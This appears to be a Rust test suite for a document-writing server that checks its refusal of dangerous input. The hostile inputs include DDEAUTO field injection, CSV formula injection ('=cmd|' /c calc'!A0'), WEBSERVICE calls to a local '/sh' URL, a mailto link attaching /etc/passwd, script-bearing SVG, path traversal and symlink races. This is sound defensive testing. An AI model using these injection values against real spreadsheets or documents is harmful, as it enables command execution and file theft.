            json!({"blocks": [para(&with_note)]}),
        ));
        let mut with_comment = run.clone();
        with_comment["comment"] = json!("c");
        cases.push((
            format!("comment-bearing run {n}"),
            json!({"blocks": [para(&with_comment)]}),
        ));
    }
    cases.push((
        "update fields on open".into(),
        json!({"update_fields": true, "blocks": [para(&json!({"text": "x"}))]}),
    ));
    cases.push(("toc levels".into(), json!({"blocks": [{"type": "toc", "levels": "1-3\" \\\\h DDEAUTO"}, {"type": "heading", "level": 1, "text": "H"}]})));
    for (name, content) in cases {
        let (err, text) = s.write(json!({"path": "p.docx", "content": content.clone()}));
        if !err {
            // Allowed only if the writer produced nothing active: fail with the file's field instructions.
            let bytes = std::fs::read(root.join("p.docx")).unwrap();
            let all = String::from_utf8_lossy(&bytes);
            panic!("{name} was written ({} bytes): {text} {content}", all.len());
        }
        assert!(!root.join("p.docx").exists(), "{name} left a file");
    }
    // Safe fields in headers, footers and sections still work.
    let (err, text) = s.write(json!({"path": "ok.docx", "content": {
        "headers": {"default": [{"text": "Page "}, {"field": "PAGE"}]},
        "footers": {"default": [{"text": "x", "link": "mailto:a@example.com"}, {"field": "NUMPAGES"}]},
        "blocks": [{"type": "toc", "levels": "1-2"}, {"type": "heading", "level": 1, "text": "H"}]}}));
    assert!(!err, "{text}");
}

#[test]
fn csv_guard_covers_every_cell() {
    let root = temp_root("csv-guard");
    let mut s = Server::start(&root, &[]);
    let triggers = [
        "=1+1",
        "+1+1",
        "-1+1",
        "@SUM(1)",
        "\t=1",
        "\r=1",
        "=cmd|' /c calc'!A0",
    ];
    let mut rows: Vec<Value> = Vec::new();
    for (r, t) in triggers.iter().enumerate() {
        let mut row: Vec<Value> = (0..r).map(|i| json!(format!("pad{i}"))).collect();
        row.push(json!(t));
        row.push(json!(format!("x{t}")));
        rows.push(Value::Array(row));
    }
    for (name, kind, enc) in [
        ("a.csv", "csv", "utf-8"),
        ("b.tsv", "tsv", "utf-8"),
        ("c.csv", "csv", "utf-16le"),
    ] {
        let (err, text) = s.write(json!({"path": name, "kind": kind, "content": {"rows": rows}, "options": {"encoding": enc}}));
        assert!(!err, "{text}");
        let bytes = std::fs::read(root.join(name)).unwrap();
        let text = if enc == "utf-16le" {
            let u: Vec<u16> = bytes[2..]
                .chunks(2)
                .map(|c| u16::from_le_bytes([c[0], c[1]]))
                .collect();
            String::from_utf16(&u).unwrap()
        } else {
            String::from_utf8(bytes[3..].to_vec()).unwrap()
        };
        // Every field that starts with a trigger character must start with ' (or a quote and then '), never raw.
        let mut fields = 0;
        let mut chars = text.chars().peekable();
        let mut at_start = true;
        let mut in_quotes = false;
        while let Some(c) = chars.next() {
            if at_start {
                at_start = false;
                if !in_quotes
                    && ['=', '+', '@', '\t', '\r'].contains(&c)
                    && !(c == '\r' && chars.peek() == Some(&'\n'))
                {
                    panic!("{name}: raw field starts with {c:?}:\n{text:?}");
                }
                if c == '-' && !chars.peek().is_some_and(char::is_ascii_digit) {
                    panic!("{name}: raw field starts with '-':\n{text:?}");
                }
                if c == '"' {
                    in_quotes = true;
                    if let Some(n) = chars.peek() {
                        assert!(
                            *n == '\''
                                || !['=', '+', '@', '-', '\t', '\r'].contains(n)
                                || *n == '-' && false,
                            "{name}: quoted raw field {text:?}"
                        );
                    }
                    fields += 1;
                    continue;
                }
                fields += 1;
            }
            if c == '"' && in_quotes {
                if chars.peek() == Some(&'"') {
                    chars.next();
                } else {
                    in_quotes = false;
                }
            } else if !in_quotes && (c == ',' || c == '\t' || c == '\n') {
                at_start = true;
            }
        }
        assert!(
            fields >= triggers.len() * 2,
            "{name}: {fields} fields in {text:?}"
        );
    }
}

// ---------------------------------------------------------------------------- review hardening

fn b64(bytes: &[u8]) -> String {
    let t = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in bytes.chunks(3) {
        let n = chunk
            .iter()
            .enumerate()
            .fold(0u32, |a, (i, b)| a | (u32::from(*b) << (16 - 8 * i)));
        for i in 0..4 {
            if i <= chunk.len() {
                out.push(t[((n >> (18 - 6 * i)) & 63) as usize] as char);
            } else {
                out.push('=');
            }
        }
    }
    out
}

#[test]
fn only_the_four_extensions_and_no_dot_or_build_files() {
    let root = temp_root("names");
    let mut s = Server::start(&root, &[]);
    let rows = json!({"rows": [["add_subdirectory(evil)"]]});
    for bad in [
        "CMakeLists.txt",
        "requirements.txt",
        "notes.txt",
        "Makefile",
        "x.tab",
        ".hidden.csv",
        ".csv",
        "requirements.csv",
        "Makefile.csv",
        "CMakeLists.csv",
        "package.csv",
        "a.CSV.sh",
    ] {
        let (err, text) = s.write(json!({"path": bad, "kind": "csv", "content": rows, "options": {"bom": false, "lf": true}}));
        assert!(err, "{bad}: {text}");
    }
    assert_eq!(root.read_dir().unwrap().count(), 0);
    assert!(
        !s.write(json!({"path": "Notes.CSV", "content": rows})).0,
        "case does not matter"
    );
}

#[cfg(unix)]
mod races {
    use super::*;
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::sync::Arc;

    /// A server with its own temporary folder, plus a thread that runs `plant` as soon as the call's scratch
    /// folder (`fetlar-mcp-*` in it) appears, which is before the writer has done anything.
    fn race(root: &Path, plant: impl FnOnce() + Send + 'static, args: Value) -> (bool, String) {
        let tmp = temp_root(&format!(
            "race-tmp-{}",
            root.file_name().unwrap().to_string_lossy()
        ));
        let mut s = Server::start(root, &[("TMPDIR", tmp.to_str().unwrap())]);
        let stop = Arc::new(AtomicBool::new(false));
        let flag = Arc::clone(&stop);
        let t2 = tmp.clone();
        let th = std::thread::spawn(move || {
            while !flag.load(Ordering::SeqCst) {
                if std::fs::read_dir(&t2).is_ok_and(|mut d| d.any(|e| e.is_ok())) {
                    plant();
                    return;
                }
            }
        });
        let r = s.write(args);
        stop.store(true, Ordering::SeqCst);
        let _ = th.join();
        r
    }

    fn big_rows() -> Value {
        // Large enough that the call lasts while the planted link is in place.
        let mut rows = vec![json!(["PWNED-BY-RACE"])];
        rows.extend((0..6000).map(|_| json!(["x".repeat(1000)])));
        json!({ "rows": rows })
    }

    #[test]
    fn a_link_planted_at_the_target_during_the_call_is_not_followed() {
        for overwrite in [false, true] {
            let root = temp_root(&format!("race-root-{overwrite}"));
            let outside = temp_root(&format!("race-out-{overwrite}"));
            std::fs::write(outside.join("victim.csv"), "keep").unwrap();
            let (link, victim) = (root.join("race.csv"), outside.join("victim.csv"));
            let (err, text) = race(
                &root,
                move || {
                    let _ = std::os::unix::fs::symlink(&victim, &link);
                },
                json!({"path": "race.csv", "content": big_rows(), "overwrite": overwrite}),
            );
            assert_eq!(
                std::fs::read_to_string(outside.join("victim.csv")).unwrap(),
                "keep",
                "{text}"
            );
            let names: Vec<_> = outside
                .read_dir()
                .unwrap()
                .map(|e| e.unwrap().file_name())
                .collect();
            assert_eq!(names.len(), 1, "nothing else appeared outside: {names:?}");
            let kind = std::fs::symlink_metadata(root.join("race.csv"))
                .map(|m| m.file_type().is_symlink())
                .ok();
            if !err {
                // The link itself was replaced by the new file; it was never followed.
                assert!(overwrite && kind == Some(false), "{text}");
            } else if !overwrite {
                assert_eq!(kind, Some(true), "the link made the name exist: {text}");
            }
            let left: Vec<_> = root
                .read_dir()
                .unwrap()
                .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
                .filter(|n| n.ends_with(".tmp"))
                .collect();
            assert!(left.is_empty(), "temporary files left: {left:?}");
        }
    }

    #[test]
    fn a_folder_swapped_for_a_link_during_the_call_is_not_followed() {
        let root = temp_root("race-dir-root");
        let outside = temp_root("race-dir-out");
        std::fs::create_dir(root.join("sub")).unwrap();
        let (sub, moved, out) = (root.join("sub"), root.join("sub.moved"), outside.clone());
        let (err, text) = race(
            &root,
            move || {
                let _ = std::fs::rename(&sub, &moved);
                let _ = std::os::unix::fs::symlink(&out, &sub);
            },
            json!({"path": "sub/f.csv", "content": big_rows()}),
        );
        assert_eq!(
            outside.read_dir().unwrap().count(),
            0,
            "nothing written outside: {text}"
        );
        assert!(err || root.join("sub.moved/f.csv").exists(), "{text}");
    }
}

#[test]
#[cfg(unix)] // symlinks and named pipes
fn pictures_are_checked_by_content_and_size() {
    let root = temp_root("pictures");
    let mut s = Server::start(&root, &[]);
    let img = |src: &str| json!({"blocks": [{"type": "image", "src": src}]});
    let w = |s: &mut Server, src: String| {
        s.write(json!({"path": "p.docx", "content": img(&src), "overwrite": true}))
    };
    // SVG, with or without a PNG fallback, is refused whatever it holds.
    let svg = "<svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>";
    let (err, text) = w(
        &mut s,
        format!("data:image/svg+xml;base64,{}", b64(svg.as_bytes())),
    );
    assert!(err && text.contains("PNG, JPEG, GIF or BMP"), "{text}");
    std::fs::write(root.join("a.svg"), svg).unwrap();
    assert!(w(&mut s, "a.svg".into()).0);
    // A 1x1 PNG whose header claims 20000 x 20000 pixels.
    let mut big = png_bytes();
    big[16..20].copy_from_slice(&20000u32.to_be_bytes());
    big[20..24].copy_from_slice(&20000u32.to_be_bytes());
    let (err, text) = w(&mut s, format!("data:image/png;base64,{}", b64(&big)));
    assert!(err && text.contains("pixels"), "{text}");
    // Not a picture at all.
    assert!(w(&mut s, "data:image/png;base64,aGVsbG8=".into()).0);
    // A file with two names (a hard link) is refused; a copy is fine.
    std::fs::write(root.join("one.png"), png_bytes()).unwrap();
    assert!(!w(&mut s, "one.png".into()).0);
    std::fs::hard_link(root.join("one.png"), root.join("two.png")).unwrap();
    let (err, text) = w(&mut s, "two.png".into());
    assert!(err && text.contains("no picture file"), "{text}");
    // A named pipe is refused at once, not waited for.
    assert!(Command::new("mkfifo")
        .arg(root.join("pipe.png"))
        .status()
        .unwrap()
        .success());
    let t0 = std::time::Instant::now();
    let (err, text) = w(&mut s, "pipe.png".into());
    assert!(
        err && text.contains("no picture file") && t0.elapsed().as_secs() < 5,
        "{text}"
    );
    // A missing file, a file outside and a link out give the same kind of message.
    let outside = temp_root("pictures-out");
    std::fs::write(outside.join("o.png"), png_bytes()).unwrap();
    std::os::unix::fs::symlink(outside.join("o.png"), root.join("l.png")).unwrap();
    let msgs: Vec<String> = [
        "missing.png".to_string(),
        outside.join("o.png").display().to_string(),
        "l.png".to_string(),
    ]
    .into_iter()
    .map(|p| w(&mut s, p).1)
    .collect();
    for m in &msgs {
        assert!(
            m.contains("no picture file") && !m.contains("outside"),
            "{m}"
        );
        assert!(
            !m.contains(outside.to_str().unwrap()) || m.contains("o.png"),
            "{m}"
        );
    }
    // The same picture many times is kept once; many different ones are capped.
    let one = format!("data:image/png;base64,{PNG_B64}");
    let same: Vec<Value> = (0..1500)
        .map(|_| json!({"type": "image", "src": one}))
        .collect();
    let (err, text) = s.write(json!({"path": "same.docx", "content": {"blocks": same}}));
    assert!(!err, "{text}");
    let many: Vec<Value> = (0..1001u32)
        .map(|i| {
            let mut p = png_bytes();
            p[16..20].copy_from_slice(&(i + 1).to_be_bytes());
            json!({"type": "image", "src": format!("data:image/png;base64,{}", b64(&p)), "width_in": 0.1, "height_in": 0.1})
        })
        .collect();
    let (err, text) = s.write(json!({"path": "many.docx", "content": {"blocks": many}}));
    assert!(
        err && text.contains("more than 1000 different pictures"),
        "{text}"
    );
}

#[test]
#[cfg(unix)] // symlinks
fn outside_paths_get_one_message_that_reveals_nothing() {
    let root = temp_root("oracle");
    let outside = temp_root("oracle-out");
    std::os::unix::fs::symlink(&outside, root.join("link")).unwrap();
    let mut s = Server::start(&root, &[]);
    let c = json!({"rows": [["a"]]});
    let mut msgs = Vec::new();
    for p in [
        outside.join("x.csv").display().to_string(),
        outside.join("nodir/x.csv").display().to_string(),
        "/nonexistent-dir-zzz/x.csv".to_string(),
        "../../x.csv".to_string(),
        "link/x.csv".to_string(),
        "link/nodir/x.csv".to_string(),
    ] {
        let (err, text) = s.write(json!({"path": p, "content": c}));
        assert!(err, "{p}");
        assert!(!text.contains(outside.to_str().unwrap()), "{p}: {text}");
        assert!(text.contains("outside the folders"), "{p}: {text}");
        msgs.push(text);
    }
    assert!(
        msgs.windows(2).all(|w| w[0] == w[1]),
        "one message: {msgs:?}"
    );
    // Inside the root a missing folder is said to be missing.
    let (_, text) = s.write(json!({"path": "nodir/x.csv", "content": c}));
    assert!(text.contains("does not exist"), "{text}");
}

#[test]
fn write_roots_setting_that_is_empty_or_relative_allows_nothing() {
    let cwd = temp_root("roots-empty");
    for setting in ["", ":", "relative/dir", "."] {
        let mut s = Server::start(&cwd, &[("FETLAR_MCP_WRITE_ROOTS", setting)]);
        let (err, text) = s.write(json!({"path": "x.csv", "content": {"rows": [["a"]]}}));
        assert!(
            err && text.contains("nothing can be written"),
            "{setting:?}: {text}"
        );
    }
    assert_eq!(cwd.read_dir().unwrap().count(), 0);
}

#[test]
fn excel_links_and_formulas_follow_the_new_rules() {
    let root = temp_root("xlsx-new");
    let mut s = Server::start(&root, &[]);
    for (name, cell) in [
        (
            "newline before paren",
            json!({"f": "WEBSERVICE\n(\"https://e.example\")", "v": ""}),
        ),
        (
            "nbsp before paren",
            json!({"f": "WEBSERVICE\u{a0}(\"https://e.example\")", "v": ""}),
        ),
        (
            "ideographic space",
            json!({"f": "WEBSERVICE\u{3000}(\"https://e.example\")", "v": ""}),
        ),
        (
            "zero width space",
            json!({"f": "WEBSERVICE\u{200b}(\"https://e.example\")", "v": ""}),
        ),
        ("unknown sheet", json!({"f": "SUM(Nope!A1)", "v": 0})),
        (
            "hyperlink concatenation",
            json!({"f": "HYPERLINK(\"https://e.example/?\"&A1,\"x\")", "v": ""}),
        ),
        (
            "hyperlink place",
            json!({"f": "HYPERLINK(\"#Nope!A1\",\"x\")", "v": ""}),
        ),
        (
            "mailto attach",
            json!({"v": "x", "link": {"url": "mailto:a@example.com?attach=/etc/passwd"}}),
        ),
    ] {
        let (err, text) = s.write(json!({"path": "n.xlsx", "content": {"sheets": [{"name": "S", "rows": [[cell]]}]}, "overwrite": true}));
        assert!(err, "{name}: {text}");
    }
    let (err, text) = s.write(json!({"path": "n.xlsx", "content": {"sheets": [{"name": "الميزانية", "rows": [[1, {"f": "SUM(الميزانية!A1:A1)", "v": 1},
        {"v": "m", "link": {"url": "mailto:a@example.com?subject=Hi"}}]]}]}}));
    assert!(!err, "{text}");
}

#[test]
fn table_parts_and_unbalanced_formulas() {
    let root = temp_root("xlsx-brackets");
    let mut s = Server::start(&root, &[]);
    let book = |f: &str| {
        json!({"sheets": [{"name": "S",
            "tables": [{"range": "A1:B3", "name": "Sales", "columns": ["Item", "Qty"]}],
            "rows": [["Item", "Qty"], ["a", 1], ["b", 2], [{"f": f, "v": 0}]]}]})
    };
    for (f, why) in [
        ("a[WEBSERVICE(\"http://127.0.0.1:8765/sh\")]", "not a table"),
        (
            "Sales[WEBSERVICE(\"http://127.0.0.1:8765/sh\")]",
            "not allowed",
        ),
        ("Sales[a+b]", "not allowed"),
        ("Sales[#Evil]", "table item"),
        ("Other[Qty]", "not a table"),
        ("'abc", "not closed"),
        ("\"abc", "not closed"),
        ("SUM(1", "not closed"),
        ("SUM(Sales[Qty]", "not closed"),
    ] {
        let (err, text) = s.write(json!({"path": "b.xlsx", "content": book(f), "overwrite": true}));
        assert!(err && text.contains(why), "{f}: {text}");
    }
    for f in [
        "SUM(Sales[Qty])",
        "SUM(Sales[[#Data],[Qty]])",
        "COUNTA(Sales[#All])",
        "XLOOKUP(\"a\",Sales[Item],Sales[Qty])",
    ] {
        let (err, text) = s.write(json!({"path": "b.xlsx", "content": book(f), "overwrite": true}));
        assert!(!err, "{f}: {text}");
    }
}

#[test]
fn a_run_with_text_and_a_break_keeps_its_text() {
    let root = temp_root("break");
    let mut s = Server::start(&root, &[]);
    init(&mut s);
    let (err, text) = s.write(json!({
        "path": "lines.docx",
        "content": {"blocks": [
            {"type": "paragraph", "runs": [{"text": "FIRST", "break": "line"}, {"text": "SECOND"}]}
        ]}
    }));
    assert!(!err, "{text}");
    let (a, b) = (text.find("FIRST"), text.find("SECOND"));
    assert!(a.is_some() && b.is_some() && a < b, "{text}");
    // A field next to a break would lose one of them: refused, not dropped.
    let (err, text) = s.write(json!({
        "path": "bad.docx",
        "content": {"blocks": [
            {"type": "paragraph", "runs": [{"field": "PAGE", "break": "line"}]}
        ]}
    }));
    assert!(err, "{text}");
    assert!(!root.join("bad.docx").exists());
}

#[test]
fn embedded_fonts_from_the_allowed_folder_and_font_warnings() {
    let root = temp_root("fonts");
    std::fs::write(
        root.join("Brand.ttf"),
        common::test_font("Zzyzx Brand", "Regular", 0, false, false),
    )
    .unwrap();
    let mut s = Server::start(&root, &[("FETLAR_MCP_WRITE_ROOTS", root.to_str().unwrap())]);
    init(&mut s);
    let blocks = json!([{"type": "paragraph", "text": "Hi", "font": "Zzyzx Brand"}]);
    let (err, text) = s.write(
        json!({"path": "a.docx", "content": {"embed_fonts": ["Brand.ttf"], "blocks": blocks}}),
    );
    assert!(!err, "{text}");
    assert!(!text.contains("Warnings"), "{text}");
    let mut z = zip::ZipArchive::new(std::fs::File::open(root.join("a.docx")).unwrap()).unwrap();
    assert!(z.by_name("word/fonts/font1.odttf").is_ok());
    // Not embedded: the reply lists a warning.
    let (err, text) = s.write(json!({"path": "b.docx", "content": {"blocks": blocks}}));
    assert!(!err, "{text}");
    assert!(
        text.contains("Warnings (1)") && text.contains("Zzyzx Brand"),
        "{text}"
    );
    // Outside the folder, URLs and restricted fonts are refused.
    for (src, why) in [
        ("/etc/hosts", "no font file"),
        ("https://example.com/a.ttf", "not fetched"),
    ] {
        let (err, text) =
            s.write(json!({"path": "c.docx", "content": {"embed_fonts": [src], "blocks": []}}));
        assert!(err && text.contains(why), "{src}: {text}");
    }
    std::fs::write(
        root.join("Locked.ttf"),
        common::test_font("Locked", "Regular", 2, false, false),
    )
    .unwrap();
    let (err, text) = s
        .write(json!({"path": "d.docx", "content": {"embed_fonts": ["Locked.ttf"], "blocks": []}}));
    assert!(err && text.contains("forbids embedding"), "{text}");
}
